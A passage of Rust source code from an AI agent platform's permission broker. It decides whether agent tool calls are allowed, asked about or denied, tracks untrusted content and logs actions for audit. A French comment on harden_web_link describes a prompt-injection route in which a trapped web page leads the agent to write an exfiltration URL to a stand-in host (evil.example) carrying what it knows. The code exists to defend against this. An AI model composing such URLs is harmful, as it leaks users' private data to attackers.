            if t.questions.len() >= MAX_QUESTIONS {
                return reply(ToolState::Invalid {
                    message: format!("{MAX_QUESTIONS} questions at most per task"),
                });
            }
            let question = hubio_protocol::model::Question {
                request: self.next_request,
                op,
                question: ask.question.trim().to_owned(),
                options: ask.options(),
                recommended: ask.recommended,
                choice: None,
            };
            let request = question.request;
            let reason = question.question.clone();
            let blob = self.journal.put_blob(&serde_json::to_string(&question)?)?;
            self.emit(
                task,
                "question_asked",
                json!({"request": request, "question": blob_ref(&blob)}),
            )?;
            return reply(ToolState::Pending { request, reason });
        }
        let required = if name == PLAN_TOOL {
            self.plan_required(&arguments, &tools)
        } else if name == hubio_tools::os::OPEN_TOOL {
            // Ouvrir une chose du catalogue exige le droit de la lire : le
            // cœur seul sait ce que l'identifiant désigne.
            self.os_open_required(component, task, &arguments)
        } else if name == hubio_tools::hub::MESSAGE_TOOL {
            // From which hub to which: the core knows where the task was
            // asked. A message that can't leave is refused before the user
            // is asked about it.
            self.hub_message_required(component, task, &arguments)
        } else if name == hubio_tools::profile::SET_TOOL {
            // What can't be written is refused before the user is asked.
            self.profile_set_required(component, task, &arguments)
        } else if [AGENTS_TOOL, THREADS_TOOL].contains(&name.as_str())
            && self.is_connected(component)
        {
            // Looking is not handing work over: an agent outside can have
            // the one without the other.
            Capability::new("task", "*", "read")
                .map(|c| vec![c])
                .map_err(|e| ToolError::Invalid(e.to_string()))
        } else if name == CHANGES_TOOL || name == UNDO_TOOL {
            // Les tâches visées : le cœur seul sait lesquelles sont à
            // l'agent.
            self.changes_required(component, task, &name, &arguments)
        } else if [hubio_tools::os::SEARCH_TOOL, hubio_tools::os::RELATED_TOOL]
            .contains(&name.as_str())
        {
            // Toute la carte pour qui en a le droit ; sinon ce que la tâche
            // laisse voir (le cœur borne les résultats).
            self.broker
                .registry
                .get(&name)
                .expect("validé")
                .required(&arguments)
                .map(|_| self.os_read_required(component))
        } else {
            self.broker
                .registry
                .get(&name)
                .expect("validé")
                .required(&arguments)
                .and_then(|mut required| {
                    if let Some(ctx) = &self.broker.ctx {
                        let tool = self.broker.registry.get(&name).expect("validé");
                        for c in tool.also_reads(ctx, &arguments, false)? {
                            if !required.contains(&c) {
                                required.push(c);
                            }
                        }
                    }
                    Ok(required)
                })
        };
        let outside = self.agent_behind(task).is_some();
        if outside
            && let Ok(required) = &required
            && let Some(hub) = self.kept_hub(&name, &arguments, required)
        {
            return reply(ToolState::Invalid {
                message: format!(
                    "the hub “{hub}” is kept on this machine (Settings › Safety › Model sources): it is out of reach of an agent connected from outside"
                ),
            });
        }
        let t = self.task(task)?;
        let required = match required {
            Ok(required)
                if outside
                    && (required.iter().any(crate::connections::is_hidden)
                        || crate::connections::asks_for_hidden(&arguments)) =>
            {
                return reply(ToolState::Invalid {
                    message: "hidden files and folders (their name starts with a dot) hold keys and settings: they are out of reach of an agent connected from outside".into(),
                });
            }
            Ok(required) if !required.is_empty() => required,
            Ok(_) => anyhow::bail!("tool {name} requires no capability"),
            Err(e) => {
                return reply(ToolState::Invalid {
                    message: e.to_string(),
                });
            }
        };

        // Said now rather than after the user approved the call. Checked
        // again when it runs.
        if !self.is_core_tool(&name)
            && name != PLAN_TOOL
            && let Some(ctx) = &self.broker.ctx
            && let Err(e) = ctx.refuse_links(&required, name == "fs_stat")
        {
            return reply(ToolState::Invalid {
                message: e.to_string(),
            });
        }

        // A hub the model made up: said now, rather than asking the user to
        // allow something that can't be done.
        if name != PLAN_TOOL
            && let Some(message) = self.no_such_hub(t.hub.as_deref(), &required)
        {
            return reply(ToolState::Invalid { message });
        }

        // Chaque capability est évaluée ; la plus stricte décide. Une étape
        // du plan approuvé est évaluée comme telle.
        let manifest = self.components.get(component).expect("vérifié");
        let planned = t.plan.as_ref().and_then(|p| p.step_for(&name, &arguments));
        let verdicts: Vec<_> = required
            .iter()
            .map(|c| {
                let v = match (&t.plan, planned) {
                    (Some(plan), Some(_)) => {
                        Self::evaluate_planned(&self.policy, manifest, t, plan, c)
                    }
                    _ => Self::evaluate(&self.policy, manifest, t, c),
                };
                (c, v)
            })
            .collect();
        // An exception the user made for a connected agent holds for what it
        // has others do.
        let behind = self.agent_behind(task).filter(|id| id != component);
        let verdicts: Vec<_> = verdicts
            .into_iter()
            .map(|(c, v)| match &behind {
                Some(id) => (c, self.held_to(id, t, c, v)),
                None => (c, v),
            })
            .collect();
        // La plus stricte ; à égalité, la première.
        let (deciding, verdict) = verdicts
            .iter()
            .reduce(|best, v| {
                if v.1.decision > best.1.decision {
                    v
                } else {
                    best
                }
            })
            .map(|(c, v)| ((*c).clone(), v.clone()))
            .expect("at least one capability");
        let (deciding, verdict) =
            self.harden_web_link(t, &name, &arguments, planned, deciding, verdict);
        // Un thread range souvent le doc que le cœur vient de ranger : rien
        // ne changerait, il n'y a rien à demander.
        let verdict = if verdict.decision == Decision::Ask
            && name == hubio_tools::hub::ADD_TOOL
            && t.hub
                .as_deref()
                .is_some_and(|h| self.already_in_hub(h, &arguments))
        {
            crate::policy::Verdict {
                decision: Decision::Allow,
                reason: "already in this task's hub".into(),
            }
        } else if !t.labels.untrusted && self.only_a_new_doc(component, task, &name, &verdicts) {
            let cell = crate::safety::Cell::BaseNewDocs;
            crate::policy::Verdict {
                decision: self.policy.safety.decision(cell),
                reason: format!(
                    "{} is “{}”",
                    crate::safety::Safety::cite(cell),
                    self.policy.safety.get(cell).as_str()
                ),
            }
        } else {
            verdict
        };

        // An edit that can't be made (a block it never read, a table changed
        // since) is refused now: the user is not asked for nothing.
        if verdict.decision == Decision::Ask
            && let Some(message) = self.edit_refused(t, &name, &arguments, &verdicts)
        {
            return reply(ToolState::Invalid { message });
        }

        let request = self.next_request;
        let why = if name == PLAN_TOOL {
            let plan = Plan::parse(&arguments).expect("validé");
            format!(
                "plan of {} action(s): {}; {} ({deciding})",
                plan.steps.len(),
                plan.summary,
                verdict.reason
            )
        } else {
            format!("{} ({deciding})", verdict.reason)
        };
        let state = match verdict.decision {
            Decision::Allow => RequestState::Allowed {
                request,
                reason: why.clone(),
            },
            Decision::Ask => RequestState::Pending {
                request,
                reason: why.clone(),
            },
            Decision::Deny => RequestState::Denied {
                request,
                reason: why.clone(),
            },
        };
        let args_blob = self.journal.put_blob(&arguments.to_string())?;
        let reason_blob = self.journal.put_blob(&reason)?;
        let called = Called {
            op: op.clone(),
            tool: name.clone(),
            arguments: blob_ref(&args_blob),
            component: component.clone(),
            capabilities: required.clone(),
            capability: deciding,
            reason: blob_ref(&reason_blob),
            request,
            state: state.clone(),
            planned,
        };
        self.emit(task, "tool_called", serde_json::to_value(called)?)?;
        // La raison d'un appel à la mémoire peut citer le souvenir : pas à
        // l'audit, que « Forget » n'efface pas (elle reste dans le journal,
        // qui suit la conservation de l'historique).
        let audited_reason = if hubio_tools::memory::TOOLS.contains(&name.as_str())
            || hubio_tools::profile::TOOLS.contains(&name.as_str())
        {
            Value::Null
        } else {
            json!(reason)
        };
        self.audit(
            component.as_str(),
            json!({"type": "tool_called", "request": request, "task": task, "tool": name, "capabilities": required, "reason": audited_reason}),
        )?;
        self.audit(
            "core",
            json!({"type": "decision", "request": request, "decision": verdict.decision, "why": why}),
        )?;
        // Un thread attend l'utilisateur : le brief du Home doit le dire.
        if matches!(state, RequestState::Pending { .. })
            && self.tasks.get(&task).is_some_and(|t| self.is_thread(t))
        {
            self.home_note_event("a thread is waiting for the user's approval");
        }

        match state {
            RequestState::Allowed { .. } => self.start(task, op, request, &name, arguments, false),
            RequestState::Pending { request, reason } => {
                reply(ToolState::Pending { request, reason })
            }
            RequestState::Denied { request, reason } => {
                reply(ToolState::Denied { request, reason })
            }
        }
    }

    /// L'utilisateur répond à une question d'agent (`ask_user`). Sa réponse
    /// est de confiance : ce sont ses mots, pas un contenu lu.
    pub(crate) fn answer_question(
        &mut self,
        request: RequestId,
        choice: u32,
    ) -> anyhow::Result<Value> {
        let (task, label) =
            self.tasks
                .values()
                .find_map(|t| {
                    t.questions
                        .iter()
                        .find(|q| q.request == request)
                        .map(|q| (t, q))
                })
                .ok_or_else(|| anyhow::anyhow!("unknown question {request}"))
                .and_then(|(t, q)| {
                    anyhow::ensure!(
                        q.choice.is_none(),
                        "question {request} already has its answer"
                    );
                    anyhow::ensure!(!t.state.is_terminal(), "task {} is stopped", t.id);
                    let option = q.options.get(choice as usize).ok_or_else(|| {
                        anyhow::anyhow!("question {request} has no choice {choice}")
                    })?;
                    Ok((t.id, option.label.clone()))
                })?;
        self.emit(
            task,
            "question_answered",
            json!({"request": request, "choice": choice}),
        )?;
        self.audit(
            "user",
            json!({"type": "question_answered", "request": request, "task": task, "choice": choice}),
        )?;
        Ok(json!({"request": request, "choice": choice, "label": label}))
    }

    /// Les capabilities d'un plan : celles de toutes ses étapes, après avoir
    /// validé chacune comme un vrai appel (outil de la tâche, arguments).
    fn plan_required(
        &self,
        arguments: &Value,
        tools: &[String],
    ) -> Result<Vec<Capability>, ToolError> {
        let plan = Plan::parse(arguments)?;
        let mut required: Vec<Capability> = Vec::new();
        for (i, step) in plan.steps.iter().enumerate() {
            let n = i + 1;
            if !tools.contains(&step.tool) {
                return Err(ToolError::Invalid(format!(
                    "step {n}: tool not available for this task: {}",
                    step.tool
                )));
            }
            // Ses droits dépendent de ce que l'identifiant désigne : le cœur
            // les calcule à l'appel, pas dans un plan.
            if [hubio_tools::os::OPEN_TOOL, hubio_tools::hub::MESSAGE_TOOL]
                .contains(&step.tool.as_str())
            {
                return Err(ToolError::Invalid(format!(
                    "step {n}: {} can't be part of a plan: call it directly",
                    step.tool
                )));
            }
            self.broker
                .registry
                .validate(&step.tool, &step.arguments)
                .map_err(|e| ToolError::Invalid(format!("step {n}: {e}")))?;
            let tool = self.broker.registry.get(&step.tool).expect("validé");
            for c in tool
                .required(&step.arguments)
                .map_err(|e| ToolError::Invalid(format!("step {n}: {e}")))?
            {
                if !required.contains(&c) {
                    required.push(c);
                }
            }
        }
        if required.is_empty() {
            return Err(ToolError::Invalid(
                "this plan has no action to approve".into(),
            ));
        }
        Ok(required)
    }

    /// The call only asks because it writes, and what it writes is a new doc
    /// or table where they are kept, or one this very task made and nobody
    /// changed since: nothing of the user's is replaced, they find it there and can
    /// undo it. A rule of the user and an agent of
    /// elsewhere keep their own answer; so must a task that read what others
    /// wrote.
    fn only_a_new_doc(
        &self,
        component: &ComponentId,
        task: TaskId,
        name: &str,
        verdicts: &[(&Capability, crate::policy::Verdict)],
    ) -> bool {
        const MAKES: [&str; 3] = [
            "fs_write",
            hubio_tools::doc::EXPORT_TOOL,
            hubio_tools::sheet::CREATE_TOOL,
        ];
        const EDITS: [&str; 2] = [hubio_tools::doc::EDIT_TOOL, hubio_tools::sheet::EDIT_TOOL];
        const KEPT: [&str; 2] = ["~/Documents/Docs", "~/Documents/Tables"];
        let writes = crate::safety::Safety::cite(crate::safety::Cell::BaseWrite);
        let mut asked = verdicts
            .iter()
            .filter(|(_, v)| v.decision != Decision::Allow)
            .peekable();
        if asked.peek().is_none() || self.is_connected(component) {
            return false;
        }
        let edits = EDITS.contains(&name);
        if !edits && !MAKES.contains(&name) {
            return false;
        }
        asked.all(|(c, v)| {
            v.decision == Decision::Ask
                && v.reason.starts_with(&writes)
                && (!edits || self.is_its_own(task, c.scope()))
                && KEPT
                    .iter()
                    .any(|f| c.scope() == *f || c.scope().starts_with(&format!("{f}/")))
        })
    }

    /// `web_read` d'une tâche non fiable : une adresse que la recherche ou
    /// une page lue a rendue se lit comme les autres ; une adresse que
    /// l'agent a composée lui-même est une sortie possible (une page piégée
    /// peut lui faire écrire `https://evil.example/?d=<ce qu'il sait>`).
    /// Elle passe par la case `untrusted.network` de Settings › Safety
    /// (Balanced : demander), comme un envoi. Une étape d'un plan approuvé
    /// a été vue telle quelle par l'utilisateur.
    fn harden_web_link(
        &self,
        t: &crate::core::Task,
        name: &str,
        arguments: &serde_json::Value,
        planned: Option<usize>,
        deciding: Capability,
        verdict: crate::policy::Verdict,
    ) -> (Capability, crate::policy::Verdict) {
        if name != hubio_tools::web::READ_TOOL || !t.labels.untrusted || planned.is_some() {
            return (deciding, verdict);
        }
        let Some(Ok((url, host))) = arguments["url"].as_str().map(hubio_tools::web::web_address)
        else {
            return (deciding, verdict);
        };
        if t.web_links.contains(&url) {
            return (deciding, verdict);
        }
        let Ok(send) = Capability::new("net", &host, "send") else {
            return (deciding, verdict);
        };
        let hardened = crate::labels::harden(
            t.labels,
            t.untrusted_from.as_deref(),
            &send,
            verdict.clone(),
            &self.policy.safety,
        );
        if hardened.decision > verdict.decision {
            let reason = format!(
                "this address was not in a search result or a page read by this task, and the task read untrusted content ({}): it could carry data out",
                t.untrusted_from.as_deref().unwrap_or("an untrusted source")
            );
            (
                deciding,
                crate::policy::Verdict {
                    decision: hardened.decision,
                    reason,
                },
            )
        } else {
            (deciding, verdict)
        }
    }

    /// Évaluation d'une étape du plan approuvé : l'approbation du plan vaut
    /// « autorisé » là où la politique dirait « demander » (jamais contre un
    /// refus). L'utilisateur a vu l'appel exact, avec l'avertissement s'il y
    /// en avait un : la règle 2 (écritures d'une tâche non fiable) ne joue
    /// pas. La règle 3 (supprimer, exécuter, déléguer) ne cède que pour un
    /// plan approuvé avant le contenu non fiable (règle 5).
    pub(crate) fn evaluate_planned(
        policy: &crate::policy::Policy,
        manifest: &Manifest,
        t: &crate::core::Task,
        plan: &ApprovedPlan,
        capability: &Capability,
    ) -> crate::policy::Verdict {
        let mut verdict = Self::evaluate_unlabeled(policy, manifest, t, capability);
        if verdict.decision == Decision::Ask {
            verdict = crate::policy::Verdict {
                decision: Decision::Allow,
                reason: "planned in the approved plan".into(),
            };
        }
        let safety = &policy.safety;
        let full = crate::labels::harden(
            t.labels,
            t.untrusted_from.as_deref(),
            capability,
            verdict.clone(),
            safety,
        );
        if !t.labels.untrusted || full.decision == Decision::Allow {
            return full;
        }
        // Le plan lève seulement la case non fiable de l'action quand elle
        // est à « ask » (l'utilisateur a vu l'appel exact) : on rejuge avec
        // cette seule case ouverte, toutes les étiquettes gardées. Jamais un
        // refus réglé par l'utilisateur, ni les sorties de la machine
        // (règles 1 et 4), ni une case du modèle. La règle 3 (supprimer,
        // exécuter, déléguer) ne cède que pour un plan approuvé avant le
        // contenu non fiable (règle 5), et seulement si son refus n'est pas
        // un choix de l'utilisateur (profil Strict, case réglée à la main).
        let external = capability.kind() == "net"
            || (capability.kind() == "model" && capability.scope() != "local");
        if external {
            return full;
        }
        use crate::safety::{Cell, Choice, Profile};
        let cell = crate::safety::untrusted_cell(capability);
        let lifted = match safety.get(cell) {
            Choice::Ask => true,
            Choice::Deny => {
                cell == Cell::UntrustedDestructive
                    && plan.before_untrusted
                    && safety.profile != Profile::Strict
                    && !safety.overrides.contains_key(cell.id())
            }
            _ => false,
        };
        if !lifted {
            return full;
        }
        let mut relaxed = safety.clone();
        relaxed
            .overrides
            .insert(cell.id().to_owned(), Choice::Allow);
        crate::labels::harden(
            t.labels,
            t.untrusted_from.as_deref(),
            capability,
            verdict,
            &relaxed,
        )
    }

    /// Défait les écritures d'une tâche, de la plus récente à la plus
    /// ancienne. Chacune est journalisée (`undone`), réussie ou non ; une
    /// écriture défaite ne l'est jamais deux fois. Les opérations sont des
    /// renommages et des retraits de fichiers créés par la tâche : courtes,
    /// faites sous verrou.
    pub(crate) fn undo_task(
        &mut self,
        actor: &str,
        task: TaskId,
        only: Option<&str>,
    ) -> anyhow::Result<Vec<String>> {
        let t = self.task(task)?;
        anyhow::ensure!(
            t.state.is_terminal() || t.paused,
            "pause or stop task {task} before undoing"
        );
        anyhow::ensure!(
            self.broker.ctx.is_some(),
            "the core has no data root (hubiod --home)"
        );
        let writes: Vec<(String, hubio_tools::UndoEntry)> = self
            .events
            .get(&task)
            .into_iter()
            .flatten()
            .filter(|e| e.kind == "tool_returned")
            .filter_map(|e| serde_json::from_value::<Returned>(e.body.clone()).ok())
            .filter_map(|r| r.undo.map(|u| (r.op, u)))
            .filter(|(op, _)| only.is_none_or(|o| o == op))
            .filter(|(op, _)| !self.broker.undone.contains(&(task, op.clone())))
            .collect();
        if let Some(op) = only {
            anyhow::ensure!(
                !writes.is_empty(),
                "nothing to undo for {op} in task {task} (unknown, or already undone)"
            );
        }
        let mut messages = Vec::new();
        for (op, entry) in writes.into_iter().rev() {
            // Ce qui ne peut pas être défait maintenant reste à défaire.
            if let Some(why) = self.user_undo_blocked(task, &op, &entry) {
                messages.push(why);
                continue;
            }
            let (_, message) = self.undo_entry(actor, task, &op, &entry)?;
            messages.push(message);
        }
        Ok(messages)
    }

    /// Il reste dans cette tâche une écriture à défaire maintenant : ni déjà
    /// défaite, ni bloquée (fichier changé depuis, hub devenu celui de
    /// l'utilisateur…). Lit le seul journal de la tâche et s'arrête à la
    /// première (Pulse le demande à chaque sondage).
    pub(crate) fn has_undoable(&self, task: TaskId) -> bool {
        self.events
            .get(&task)
            .into_iter()
            .flatten()
            .filter(|e| e.kind == "tool_returned")
            .filter_map(|e| serde_json::from_value::<Returned>(e.body.clone()).ok())
            .filter_map(|r| r.undo.map(|u| (r.op, u)))
            .any(|(op, u)| {
                !self.broker.undone.contains(&(task, op.clone()))
                    && self.user_undo_blocked(task, &op, &u).is_none()
            })
    }

    /// Les écritures défaisables d'un thread, tour par tour, dans l'ordre
    /// où elles ont été faites (`list_changes`).
    pub(crate) fn list_changes(&self, thread: TaskId) -> Vec<Value> {
        let mut out = Vec::new();
        for task in self.thread_ids(thread) {
            let events = self.events.get(&task).into_iter().flatten();
            let mut tools: BTreeMap<String, String> = BTreeMap::new();
            for e in events {
                match e.kind.as_str() {
                    "tool_called" => {
                        if let Ok(c) = serde_json::from_value::<Called>(e.body.clone()) {
                            tools.insert(c.op, c.tool);
                        }
                    }
                    "tool_returned" => {
                        let Ok(r) = serde_json::from_value::<Returned>(e.body.clone()) else {
                            continue;
                        };
                        let Some(undo) = r.undo else { continue };
                        out.push(json!({
                            "task": task,
                            "op": r.op,
                            "tool": tools.get(&r.op),
                            "what": self.describe_change(&undo),
                            "undo": undo,
                            "undone": self.broker.undone.contains(&(task, r.op.clone())),
                            "ts_ms": e.ts_ms,
                        }));
                    }
                    _ => {}
                }
            }
        }
        out
    }

    /// Whether all the private things this task's tools gave it come from one
    /// of these files, opened by name (a search in a file shows others).
    pub(crate) fn read_only_these(
        &self,
        task: TaskId,
        files: &std::collections::BTreeSet<String>,
    ) -> bool {
        const BY_NAME: [&str; 6] = [
            "doc_read",
            "doc_edit",
            "sheet_read",
            "sheet_edit",
            "fs_read",
            "os_open",
        ];
        let events = self.events.get(&task).map(Vec::as_slice).unwrap_or(&[]);
        let known: std::collections::BTreeSet<String> = events
            .iter()
            .filter(|e| e.kind == "tool_called")
            .filter_map(|e| serde_json::from_value::<Called>(e.body.clone()).ok())
            .filter(|c| {
                let mut fs = c
                    .capabilities
                    .iter()
                    .filter(|c| c.kind() == "fs")
                    .peekable();
                BY_NAME.contains(&c.tool.as_str())
                    && fs.peek().is_some()
                    && fs.all(|c| files.contains(c.scope()))
            })
            .map(|c| c.op)
            .collect();
        events
            .iter()
            .filter(|e| e.kind == "tool_returned")
            .all(
                |e| match serde_json::from_value::<Returned>(e.body.clone()) {
                    Ok(r) => !r.labels.private || known.contains(&r.op),
                    Err(_) => false,
                },
            )
    }

    /// What a task read of the user's: the files it names, and whether there
    /// is more than them (a search, a list, what the one who asked knew).
    pub(crate) fn private_reads(&self, task: TaskId) -> (Vec<String>, bool) {
        self.private_reads_in(task, usize::MAX)
    }

    /// Whether what is private in this task was all said earlier in its
    /// conversation: it looked at nothing itself.
    pub(crate) fn private_from_history(&self, task: TaskId) -> bool {
        let events = self.events.get(&task).map(Vec::as_slice).unwrap_or(&[]);
        !self.birth_labels(task).private
            && events.iter().any(|e| {
                e.kind == "labels_added"
                    && e.body["from"]
                        .as_str()
                        .is_some_and(|f| f.ends_with("_history"))
            })
            && !events
                .iter()
                .any(|e| e.kind == "tool_returned" && e.body["labels"]["private"] == true)
    }

    /// The words this task searched the user's things for, when a search gave
    /// it something private.
    pub(crate) fn private_searches(&self, task: TaskId) -> Vec<String> {
        let mut out: Vec<String> = Vec::new();
        for e in self.events.get(&task).into_iter().flatten() {
            if e.kind != "tool_returned" {
                continue;
            }
            let Ok(r) = serde_json::from_value::<Returned>(e.body.clone()) else {
                continue;
            };
            let Some(call) = self.broker.ops.get(&(task, r.op)) else {
                continue;
            };
            let words = match call.tool.as_str() {
                "os_search" => &call.arguments["query"],
                "fs_search" => &call.arguments["pattern"],
                _ => continue,
            };
            let words = words.as_str().unwrap_or_default().trim();
            if r.labels.private && !words.is_empty() && !out.iter().any(|w| w == words) {
                out.push(words.to_owned());
            }
        }
        out
    }

    /// [`Core::private_reads`], in the task's first events only.
    pub(crate) fn private_reads_in(&self, task: TaskId, first: usize) -> (Vec<String>, bool) {
        let asked_by = self.tasks.get(&task).and_then(|t| t.parent);
        let mut more = asked_by
            .and_then(|p| self.tasks.get(&p))
            .is_some_and(|p| p.labels.private);
        let mut files: Vec<String> = Vec::new();
        let mut called: BTreeMap<String, Vec<Capability>> = BTreeMap::new();
        for e in self.events.get(&task).into_iter().flatten().take(first) {
            match e.kind.as_str() {
                "tool_called" => {
                    if let Ok(c) = serde_json::from_value::<Called>(e.body.clone()) {
                        called.insert(c.op, c.capabilities);
                    }
                }
                "tool_returned" => {
                    let Ok(r) = serde_json::from_value::<Returned>(e.body.clone()) else {
                        continue;
                    };
                    if !r.labels.private {
                        continue;
                    }
                    let read: Vec<&Capability> = called
                        .get(&r.op)
                        .into_iter()
                        .flatten()
                        .filter(|c| c.kind() == "fs" && c.action() == "read")
                        .collect();
                    more |= read.is_empty();
                    for c in read {
                        if !files.iter().any(|f| f == c.scope()) {
                            files.push(c.scope().to_owned());
                        }
                    }
                }
                _ => {}
            }
        }
        more |= files.is_empty();
        (files, more)
    }

    /// Lance l'exécution d'une opération autorisée.
    fn start(
        &mut self,
        task: TaskId,
        op: String,
        request: RequestId,
        name: &str,
        arguments: Value,
        resumed: bool,
    ) -> anyhow::Result<Step> {
        let ctx = self
            .broker
            .ctx
            .clone()
            .ok_or_else(|| anyhow::anyhow!("the core has no data root (hubiod --home)"))?;
        let tool = self
            .broker
            .registry
            .get(name)
            .ok_or_else(|| anyhow::anyhow!("unknown tool: {name}"))?;
        if !resumed {
            self.emit(task, "tool_started", json!({"op": op}))?;
        }
        let arguments = if name == hubio_tools::board::SET_TOOL {
            match self.tasks.get(&task).and_then(|t| t.agent.clone()) {
                Some(caller) => self.overview_dressed(&caller, task, arguments),
                None => arguments,
            }
        } else {
            arguments
        };
        self.broker.in_flight.insert((task, op.clone()));
        Ok(Step::RunTool(ToolTicket {
            task,
            op,
            request,
            tool,
            arguments,
            ctx,
            resumed,
        }))
    }

    /// Dernier temps d'un appel d'outil, sous verrou : journaliser le
    /// résultat, régler l'action, répondre à l'agent.
    pub fn finish_tool(&mut self, ticket: ToolTicket, outcome: TicketOutcome) -> Response {
        self.index.catalog.dirty = true;
        self.broker
            .in_flight
            .remove(&(ticket.task, ticket.op.clone()));
        let mut response = match self.record_result(&ticket, outcome) {
            Ok(state) => Response::ok(state),
            Err(e) => Response::err(e),
        };
        // A connected agent sends what it gets to its own provider: held
        // back here when Settings › Safety says so.
        if let Some(agent) = self
            .tasks
            .get(&ticket.task)
            .and_then(|t| t.agent.clone())
            .filter(|_| {
                self.tasks
                    .get(&ticket.task)
                    .is_some_and(|t| self.is_connected_work(t))
            })
        {
            response = self
                .connector_response(&agent, ticket.task, &ticket.op, response)
                .unwrap_or_else(Response::err);
        }
        self.settle_hub_messages();
        response
    }

    /// What this capability read is a file the task itself made, as it left
    /// it (for an edit: as it was just before).
    fn reads_its_own(
        &self,
        task: TaskId,
        capability: &Capability,
        undo: Option<&hubio_tools::UndoEntry>,
    ) -> bool {
        let Some(left) = self
            .tasks
            .get(&task)
            .and_then(|t| t.own_files.get(capability.scope()))
        else {
            return false;
        };
        if capability.kind() != "fs" {
            return false;
        }
        match undo {
            Some(hubio_tools::UndoEntry::Revert { path, before, .. }) => {
                path == capability.scope() && before == left
            }
            _ => self.is_its_own(task, capability.scope()),
        }
    }

    /// The task made this file, and it stands as it left it.
    fn is_its_own(&self, task: TaskId, path: &str) -> bool {
        self.tasks
            .get(&task)
            .and_then(|t| t.own_files.get(path))
            .is_some_and(|left| self.file_digest(path).as_ref() == Some(left))
    }

    /// Keeps the fingerprint of a file the task just made, or edited after
    /// making it. An edit of a file somebody else changed since drops it.
    fn note_own_file(&mut self, task: TaskId, undo: Option<&hubio_tools::UndoEntry>) {
        use hubio_tools::UndoEntry;
        let (path, digest) = match undo {
            Some(UndoEntry::Remove { path }) => (path, self.file_digest(path)),
            // What it wrote, even if somebody saved just after.
            Some(UndoEntry::Revert {
                path,
                before,
                after,
            }) => {
                let Some(t) = self.tasks.get_mut(&task) else {
                    return;
                };
                if t.own_files.get(path) != Some(before) {
                    t.own_files.remove(path);
                    return;
                }
                (path, Some(after.clone()))
            }
            _ => return,
        };
        if let Some(t) = self.tasks.get_mut(&task) {
            match digest {
                Some(d) => t.own_files.insert(path.clone(), d),
                None => t.own_files.remove(path),
            };
        }
    }

    fn file_digest(&self, path: &str) -> Option<String> {
        hubio_tools::doc::file_digest(self.broker.ctx.as_deref()?, path)
    }

    fn record_result(
        &mut self,
        ticket: &ToolTicket,
        outcome: TicketOutcome,
    ) -> anyhow::Result<ToolState> {
        let mut picture = None;
        // Les outils d'orchestration sont calculés ici, par le cœur.
        let outcome = match outcome {
            // The card was drawn out of sight while nothing was locked.
            TicketOutcome::Ran(Ok(run))
                if ticket.tool.name() == hubio_tools::widget::CHECK_TOOL =>
            {
                let mut drawn: Option<Drawn> =
                    serde_json::from_str(&run.output).unwrap_or_default();
                picture = drawn.as_mut().and_then(|d| d.picture.take());
                // A connected agent only gets the text.
                if self
                    .tasks
                    .get(&ticket.task)
                    .is_some_and(|t| self.is_connected_work(t))
                {
                    picture = None;
                }
                TicketOutcome::Ran(self.widget_check_tool(
                    &ticket.arguments,
                    drawn.and_then(|d| d.facts),
                    picture.is_some(),
                ))
            }
            // The same for the widgets of an overview.
            TicketOutcome::Ran(Ok(run)) if ticket.tool.name() == hubio_tools::board::SET_TOOL => {
                let mut seen: hubio_tools::board::Seen =
                    serde_json::from_str(&run.output).unwrap_or_default();
                picture = seen.picture.take();
                // A connected agent only gets the text.
                if self
                    .tasks
                    .get(&ticket.task)
                    .is_some_and(|t| self.is_connected_work(t))
                {
                    picture = None;
                    seen.pictured = None;
                }
                let ran = self.run_core_tool(ticket);
                if ran.is_err() {
                    picture = None;
                }
                TicketOutcome::Ran(ran.map(|r| crate::board::with_seen(r, &seen)))
            }
            TicketOutcome::Ran(Ok(_)) if self.is_core_tool(ticket.tool.name()) => {
                TicketOutcome::Ran(self.run_core_tool(ticket))
            }
            other => other,
        };
        let (content, is_error, labels, undo, indeterminate) = match outcome {
            TicketOutcome::Ran(Ok(run)) => (run.output, false, run.labels, run.undo, false),
            TicketOutcome::Ran(Err(e)) => (e.to_string(), true, Labels::default(), None, false),
            TicketOutcome::Indeterminate => (
                "unknown result: the core stopped during this action; check the state before trying again".to_owned(),
                true,
                Labels::default(),
                None,
                true,
            ),
        };
        // Les étiquettes des chemins touchés s'ajoutent à celles que rend
        // l'outil, même en cas d'erreur (un message d'erreur peut citer le
        // contenu). Elles passent sur la tâche avant que l'agent voie le
        // résultat.
        let capabilities = self
            .requests
            .get(&ticket.request)
            .map(|(p, _)| p.capabilities.clone())
            .unwrap_or_default();
        let mut read = capabilities.clone();
        read.retain(|c| !self.reads_its_own(ticket.task, c, undo.as_ref()));
        let (touched, mut source) = self.labels.of_call(&read);
        let mut labels = labels.union(touched);
        // A search goes down into folders that have their own labels: the
        // names it found there count as listing them.
        if ticket.tool.name() == "fs_search" && !is_error {
            for folder in searched_folders(&content) {
                let l = self.labels.of_path(&folder);
                if l.untrusted && source.is_none() {
                    source = Some(folder);
                }
                labels = labels.union(l);
            }
        }
        // What a component installed from elsewhere answers is not the
        // user's: untrusted, like the Web.
        if let Some(from) = self.external_component_of(ticket.tool.as_ref()) {
            labels.untrusted = true;
            source.get_or_insert(from);
        }
        if !is_error
            && matches!(
                ticket.tool.name(),
                hubio_tools::web::SEARCH_TOOL | hubio_tools::web::READ_TOOL
            )
            && let Some(t) = self.tasks.get_mut(&ticket.task)
        {
            t.web_links.extend(web_links_of(&content));
        }
        if !is_error && crate::models::opens_pictures(ticket.tool.name()) {
            self.note_picture(ticket.task, &content);
        }
        let (content, truncated) = hubio_tools::truncate(content);
        let blob = match self.journal.put_blob(&content) {
            Ok(b) => b,
            Err(e) => {
                self.forget_unrecorded(undo.as_ref());
                return Err(e);
            }
        };
        let returned = Returned {
            op: ticket.op.clone(),
            request: ticket.request,
            content: blob_ref(&blob),
            is_error,
            truncated,
            labels,
            source,
            undo: undo.clone(),
            indeterminate,
        };
        if let Err(e) = serde_json::to_value(returned)
            .map_err(anyhow::Error::from)
            .and_then(|v| self.emit(ticket.task, "tool_returned", v))
        {
            self.forget_unrecorded(undo.as_ref());
            return Err(e);
        }
        if let Some(hubio_tools::UndoEntry::MoveBack { from, to }) = &undo {
            self.note_trashed(from, to);
        }
        let actor = self
            .requests
            .get(&ticket.request)
            .map(|(p, _)| p.component.to_string())
            .unwrap_or_default();
        self.audit(
            &actor,
            json!({"type": "tool_returned", "request": ticket.request, "task": ticket.task, "tool": ticket.tool.name(), "is_error": is_error, "undo": undo}),
        )?;
        // Un fichier qu'un agent crée en travaillant dans un hub est rangé
        // dans ce hub (la note ou le tableau que l'agent généraliste y écrit).
        // Un échec ici n'annule pas l'écriture, qui a réussi : il est audité.
        if !is_error
